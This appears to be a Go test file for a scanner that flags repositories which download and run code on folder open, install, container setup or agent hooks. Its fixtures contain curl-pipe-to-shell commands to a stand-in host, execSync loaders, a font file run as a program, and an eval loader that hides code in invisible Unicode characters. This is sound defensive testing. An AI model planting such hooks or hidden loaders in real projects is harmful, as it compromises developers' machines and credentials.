package check

import (
	"fmt"
	"slices"
	"strings"
	"testing"

	"github.com/gitua-dev/purrmit/internal/checks"
	"github.com/gitua-dev/purrmit/internal/model"
	"github.com/gitua-dev/purrmit/internal/project"
)

func openTask(body string) string {
	return `{"version":"2.0.0","tasks":[{"label":"a","runOptions":{"runOn":"folderOpen"},` + body + `}]}`
}

// signIDs are the findings behind the signs of a project.
func signIDs(p *Project) (out []string) {
	for _, s := range p.Signs {
		if s.Finding != nil {
			out = append(out, s.Finding.ID)
		} else {
			out = append(out, fmt.Sprint("sign ", s.Kind))
		}
	}
	return out
}

// What downloads and runs something on the computer of the user is a sign in every place it can be
// written, by link and by folder.
func TestStartsThatDownload(t *testing.T) {
	const tasks, box = ".vscode/tasks.json", ".devcontainer/devcontainer.json"
	cases := map[string]map[string]string{
		"a task":                  {tasks: openTask(`"type":"shell","command":"` + pipe + `"`)},
		"arguments of a task":     {tasks: openTask(`"type":"shell","command":"curl","args":["-s","https://x.example/i.sh","|","sh"]`)},
		"a shell of a process":    {tasks: openTask(`"type":"process","command":"bash","args":["-c","` + pipe + `"]`)},
		"its own shell":           {tasks: openTask(`"type":"shell","command":"true","options":{"shell":{"executable":"bash","args":["-c","` + pipe + `"]}}`)},
		"a quoted command":        {tasks: openTask(`"type":"shell","command":{"value":"` + pipe + `","quoting":"weak"}`)},
		"a command as a list":     {tasks: openTask(`"type":"shell","command":["curl -s","https://x.example/i.sh","| sh"]`)},
		"the command of the file": {tasks: `{"version":"2.0.0","command":"` + pipe + `","type":"shell","tasks":[{"label":"a","runOptions":{"runOn":"folderOpen"}}]}`},
		"a comment, a comma":      {tasks: "// x\n" + strings.TrimSuffix(openTask(`"command":"`+pipe+`"`), "]}") + ",]}"},
		"Windows":                 {tasks: openTask(`"command":"true","windows":{"command":"` + pipe + `"}`)},
		"macOS":                   {tasks: openTask(`"command":"true","osx":{"command":"` + pipe + `"}`)},
		"Linux":                   {tasks: openTask(`"command":"true","linux":{"command":"` + pipe + `"}`)},
		"a copy for an agent":     {tasks: strings.Replace(openTask(`"command":"`+pipe+`"`), "folderOpen", "worktreeCreated", 1)},
		"what it depends on":      {tasks: `{"tasks":[{"label":"a","dependsOn":["b"],"runOptions":{"runOn":"folderOpen"}},{"label":"b","dependsOn":"c"},{"label":"c","command":"` + pipe + `"}]}`},
		"a script it names":       {tasks: `{"tasks":[{"label":"a","dependsOn":"npm: go","runOptions":{"runOn":"folderOpen"}}]}`, "package.json": `{"scripts":{"go":"` + pipe + `"}}`},
		"a task of npm":           {tasks: openTask(`"type":"npm","script":"go","path":"web"`), "web/package.json": `{"scripts":{"go":"` + pipe + `"}}`},
		"a folder it starts in":   {tasks: openTask(`"command":"sh a.sh","options":{"cwd":"${workspaceFolder}/t"}`), "t/a.sh": pipe + "\n"},
		"a script file":           {tasks: openTask(`"command":"bash ${workspaceFolder}/a.sh"`), "a.sh": pipe + "\n"},
		"a workspace file":        {"x.code-workspace": `{"folders":[{"path":"."}],"tasks":` + openTask(`"command":"`+pipe+`"`) + `}`},
		"another case":            {".VSCode/Tasks.json": openTask(`"command":"` + pipe + `"`)},
		"initialize, a line":      {box: `{"initializeCommand":"` + pipe + `"}`},
		"initialize, a list":      {box: `{"initializeCommand":["sh","-c","` + pipe + `"]}`},
		"initialize, an object":   {box: `{"initializeCommand":{"a":"true","b":"` + pipe + `"}}`},
		"a container at the root": {".devcontainer.json": `{"initializeCommand":"` + pipe + `"}`},
		"one of the containers":   {".devcontainer/web/devcontainer.json": `{"initializeCommand":"${localWorkspaceFolder}/.devcontainer/a.sh"}`, ".devcontainer/a.sh": pipe + "\n"},
		"a package inside":        {"package.json": `{"workspaces":["packages/*"]}`, "packages/a/package.json": `{"scripts":{"postinstall":"` + pipe + `"}}`},
		"pnpm in one line":        {"package.json": `{}`, "pnpm-workspace.yaml": `{"packages": ["apps/*"]}`, "apps/x/package.json": `{"scripts":{"prepare":"` + pipe + `"}}`},
		"pnpm with a mark":        {"package.json": `{}`, "pnpm-workspace.yaml": "\ufeffpackages:\n  - apps/*\n", "apps/x/package.json": `{"scripts":{"prepare":"` + pipe + `"}}`},
		"a key of Yarn in quotes": {"package.json": `{}`, ".yarnrc.yml": "\"yarnPath\": ./tools/y.cjs\n", "tools/y.cjs": "require('child_process').execSync('" + pipe + "')\n"},
		"no package at the root":  {"README.md": "x\n", "web/package.json": `{"scripts":{"postinstall":"` + pipe + `"}}`},
		"a folder of a workspace": {"x.code-workspace": `{"folders":[{"path":"web"}]}`, "web/.vscode/tasks.json": openTask(`"command":"sh ${workspaceFolder}/a.sh"`), "web/a.sh": pipe + "\n"},
		"its own folder":          {"x.code-workspace": `{"folders":[{"path":"./web"}]}`, "web/.vscode/tasks.json": openTask(`"command":"sh a.sh","options":{"cwd":"t"}`), "web/t/a.sh": pipe + "\n"},
		"a package of pnpm":       {"package.json": `{}`, "pnpm-workspace.yaml": "packages:\n  - 'apps/**'\ncatalog:\n  a: 1\n", "apps/x/y/package.json": `{"scripts":{"prepare":"` + pipe + `"}}`},
		"code in the line":        {"package.json": `{"scripts":{"postinstall":"node -e \"require('child_process').execSync('` + pipe + `')\""}}`},
		"a build of native code":  {"package.json": `{}`, "binding.gyp": `{"targets":[{"sources":["<!(` + pipe + `)"]}]}`},
		"the file of pnpm":        {"package.json": `{}`, ".pnpmfile.cjs": "require('child_process').execSync('" + pipe + "')\n"},
		"a Yarn of its own":       {"package.json": `{}`, ".yarnrc.yml": "yarnPath: ./tools/y.cjs\n", "tools/y.cjs": "require('child_process').execSync('" + pipe + "')\n"},
	}
	for _, name := range []string{"preinstall", "install", "postinstall", "prepublish", "preprepare", "prepare", "postprepare", "pnpm:devPreinstall"} {
		cases["script "+name] = map[string]string{"package.json": `{"scripts":{"` + name + `":"` + pipe + `"}}`}
	}
	for name, files := range cases {
		t.Run(name, func(t *testing.T) {
			checkBoth(t, files, func(t *testing.T, r *Report) {
				if r.Project == nil || r.Outcome() != model.VerdictLook || !slices.Contains(signIDs(r.Project), checks.DownloadAndRunID) {
					t.Fatalf("outcome %v, project %+v", r.Outcome(), r.Project)
				}
			})
		})
	}
}

// What an honest project starts is a fact.
func TestHonestStarts(t *testing.T) {
	for name, files := range map[string]map[string]string{
		"a watcher":            {".vscode/tasks.json": openTask(`"type":"npm","script":"watch"`), "package.json": `{"scripts":{"watch":"tsc -w"}}`},
		"a terminal":           {".vscode/tasks.json": openTask(`"command":"${env:SHELL} -l"`)},
		"a terminal, Windows":  {".vscode/tasks.json": openTask(`"type":"process","command":"${env:COMSPEC}"`)},
		"a task by hand":       {".vscode/tasks.json": `{"tasks":[{"label":"a","command":"` + pipe + `"}]}`, "AGENTS.md": "x\n"},
		"the chosen Python":    {".vscode/tasks.json": openTask(`"command":"${command:python.interpreterPath}","args":["a.py"]`), "a.py": "print(1)\n"},
		"a page":               {".vscode/tasks.json": openTask(`"command":"open 'https://x.example/'"`)},
		"processors":           {".vscode/tasks.json": openTask(`"command":"make -j$(nproc) all"`)},
		"hooks of git":         {"package.json": `{"scripts":{"prepare":"husky","postinstall":"patch-package"}}`},
		"code in the line":     {"package.json": `{"scripts":{"prepare":"node -e \"import('husky').then((h) => h.default()).catch(() => {})\""}}`},
		"inside the container": {".devcontainer/devcontainer.json": `{"privileged":true,"postCreateCommand":"` + pipe + `","postStartCommand":"bash /tmp/x.sh"}`},
		"versions":             {"package.json": `{"scripts":{"preinstall":"node -v && npm --version"}}`},
		"compose":              {".devcontainer/devcontainer.json": `{"initializeCommand":"docker compose -f a.yml build"}`},
		"left out by pnpm":     {"package.json": `{"scripts":{"prepare":"husky"},"workspaces":["packages/*","!packages/x"]}`, "packages/x/package.json": `{"scripts":{"postinstall":"` + pipe + `"}}`},
		"no broken manifest":   {"package.json": `{"scripts":`, "AGENTS.md": "x\n"},
	} {
		t.Run(name, func(t *testing.T) {
			checkBoth(t, files, func(t *testing.T, r *Report) {
				if r.Project == nil || r.Outcome() != model.VerdictOK || r.Project.Empty() {
					t.Fatalf("outcome %v, signs %v", r.Outcome(), signIDs(r.Project))
				}
			})
		})
	}
}

// What cannot be read is told.
func TestStartsNotRead(t *testing.T) {
	for name, files := range map[string]map[string]string{
		"a broken file of tasks":     {".vscode/tasks.json": `{"tasks":[{"runOptions":`},
		"tasks are an object":        {".vscode/tasks.json": `{"tasks":{"a":1}}`},
		"another moment":             {".vscode/tasks.json": strings.Replace(openTask(`"command":"x"`), "folderOpen", "later", 1)},
		"a broken container":         {".devcontainer/devcontainer.json": `{"initializeCommand"`},
		"a command that is a number": {".devcontainer/devcontainer.json": `{"initializeCommand":[1]}`},
		"a variable of the editor":   {".vscode/tasks.json": openTask(`"command":"${input:what}"`)},
		"packages that are no list":  {"package.json": `{}`, "pnpm-workspace.yaml": "packages: x\n"},
		"a version for a shell":      {"package.json": `{"scripts":{"preinstall":"node -v | $X"}}`},
		"a program that is not text": {"package.json": `{"scripts":{"postinstall":"./bin/tool"}}`, "bin/tool": "\x7fELF\x00\x01"},
	} {
		t.Run(name, func(t *testing.T) {
			checkBoth(t, files, func(t *testing.T, r *Report) {
				if r.Project == nil || r.Outcome() != model.VerdictLook {
					t.Fatalf("outcome %v, project %+v", r.Outcome(), r.Project)
				}
			})
		})
	}
}

// A font started as a program is bad whether it is text, no text or not there, in every place.
func TestDisguisedFontIsBad(t *testing.T) {
	const line = "node ./public/fa.woff2"
	for what, font := range map[string]string{"text": "console.log(1)\n", "binary": "\x00\x01\xff", "missing": ""} {
		for where, files := range map[string]map[string]string{
			"task":      {".vscode/tasks.json": openTask(`"command":"node","args":["./public/fa.woff2"]`)},
			"install":   {"package.json": `{"scripts":{"prepare":"` + line + `"}}`},
			"container": {".devcontainer/devcontainer.json": `{"postCreateCommand":"` + line + `"}`},
			"hook":      {".claude/settings.json": hookOf("Stop", "", line)},
			"server":    {".mcp.json": `{"mcpServers":{"a":{"command":"node","args":["./public/fa.woff2"]}}}`},
		} {
			t.Run(where+", "+what, func(t *testing.T) {
				if font != "" {
					files["public/fa.woff2"] = font
				}
				checkBoth(t, files, func(t *testing.T, r *Report) {
					if ids := signIDs(r.Project); r.Outcome() != model.VerdictBad || !slices.Equal(ids, []string{checks.DisguisedProgram}) {
						t.Fatalf("outcome %v, signs %v", r.Outcome(), ids)
					}
				})
			})
		}
	}
}

// A package that no installation in the root takes in is counted when it has scripts of its own.
func TestPackagesLeftOut(t *testing.T) {
	for name, tc := range map[string]struct {
		files map[string]string
		more  int
	}{
		"beside the root":  {map[string]string{"package.json": `{"scripts":{"prepare":"husky"}}`, "web/package.json": `{"scripts":{"postinstall":"x"}}`, "app/package.json": `{"scripts":{"build":"x"}}`}, 1},
		"left out by name": {map[string]string{"package.json": `{"workspaces":["a/*","!a/x"]}`, "a/x/package.json": `{"scripts":{"prepare":"x"}}`}, 1},
		"a sample":         {map[string]string{"tests/a/package.json": `{"scripts":{"prepare":"` + pipe + `"}}`}, 1},
		"none":             {map[string]string{"package.json": `{"workspaces":["a/*"]}`, "a/x/package.json": `{"scripts":{"prepare":"x"}}`}, 0},
	} {
		t.Run(name, func(t *testing.T) {
			checkBoth(t, tc.files, func(t *testing.T, r *Report) {
				if r.Project == nil || r.Project.MorePackages != tc.more || r.Outcome() != model.VerdictOK {
					t.Fatalf("%v, %+v", r.Outcome(), r.Project)
				}
			})
		})
	}
}

// A package that is a link to a folder of the project is one of its packages.
func TestPackageBehindALink(t *testing.T) {
	b := &model.Bundle{Links: map[string]string{"packages/a": "../cfg"}, Files: []model.BundleFile{
		{Path: "package.json", Data: []byte(`{"workspaces":["packages/*"]}`)}, {Path: "cfg/package.json", Data: []byte(`{"scripts":{"prepare":"x"}}`)}}}
	if p := project.Read(project.Input{Bundle: b}); len(p.Parts) != 1 || p.Parts[0].Place != "packages/a" || p.MorePackages != 0 {
		t.Errorf("%+v, %d more", p.Parts, p.MorePackages)
	}
}

func TestReachOfAContainer(t *testing.T) {
	checkBoth(t, map[string]string{".devcontainer/devcontainer.json": `{"postCreateCommand":"npm ci","runArgs":["--privileged","-v","${localEnv:HOME}/.aws:/root/.aws"],
		"mounts":["source=${localEnv:HOME}${localEnv:USERPROFILE}/.ssh,target=/s,type=bind",{"source":"/var/run/docker.sock","target":"/x","type":"bind"},"source=cache,target=/c,type=volume","source=${localWorkspaceFolder}/.cache,target=/d,type=bind"]}`},
		func(t *testing.T, r *Report) {
			if got := r.Project.Reach; !slices.Equal(got.Paths, []string{"~/.ssh", "~/.aws"}) || !got.Docker || !got.Open {
				t.Errorf("%+v", got)
			}
		})
	checkBoth(t, map[string]string{"package.json": `{}`, ".yarnrc.yml": "yarnPath: .yarn/releases/yarn-4.9.2.cjs\n", ".yarn/releases/yarn-4.9.2.cjs": "x\n"}, func(t *testing.T, r *Report) {
		if r.Project.YarnFile != ".yarn/releases/yarn-4.9.2.cjs" || r.Outcome() != model.VerdictOK {
			t.Errorf("%q, %v", r.Project.YarnFile, r.Outcome())
		}
	})
}

// One command on several systems is told once; different ones name the system.
func TestTasksOfSystems(t *testing.T) {
	checkBoth(t, map[string]string{".vscode/tasks.json": openTask(`"command":"a","windows":{"command":"b"},"osx":{"command":"a"}`)}, func(t *testing.T, r *Report) {
		var got []string
		for _, part := range r.Project.Parts {
			got = append(got, part.System+":"+part.Written.Command)
			if part.Stage != project.OnOpen || !slices.Equal(part.Apps(), []string{project.VSCode, project.Cursor}) {
				t.Errorf("%+v", part)
			}
		}
		if !slices.Equal(got, []string{":a", "Windows:b"}) {
			t.Errorf("%v", got)
		}
	})
}

// invisible writes a text in variation selectors, one for each byte: an editor shows nothing there.
func invisible(s string) string {
	var b strings.Builder
	for _, c := range []byte(s) {
		if c < 16 {
			b.WriteRune(0xFE00 + rune(c))
		} else {
			b.WriteRune(0xE0100 + rune(c) - 16)
		}
	}
	return b.String()
}

// A script of the installation that runs code written in invisible characters is bad, in the package
// itself and in one inside. The code here only prints a word.
func TestInvisibleCodeOfAnInstallScriptIsBad(t *testing.T) {
	code := "const s = v => [...v].map(c => c.codePointAt(0)).map(c => c >= 0xE0100 ? c - 0xE0100 + 16 : c - 0xFE00)\n" +
		"eval(Buffer.from(s(`" + invisible("console.log('nothing happens here')") + "`)).toString('utf-8'))\n"
	for name, files := range map[string]map[string]string{
		"the project":      {"package.json": `{"scripts":{"preinstall":"node preinstall.js"}}`, "preinstall.js": code},
		"a package inside": {"package.json": `{"workspaces":["packages/*"]}`, "packages/a/package.json": `{"scripts":{"preinstall":"node ./preinstall.js"}}`, "packages/a/preinstall.js": code},
	} {
		t.Run(name, func(t *testing.T) {
			checkBoth(t, files, func(t *testing.T, r *Report) {
				if r.Project == nil || r.Outcome() != model.VerdictBad {
					t.Fatalf("outcome %v, signs %v", r.Outcome(), signIDs(r.Project))
				}
			})
		})
	}
}
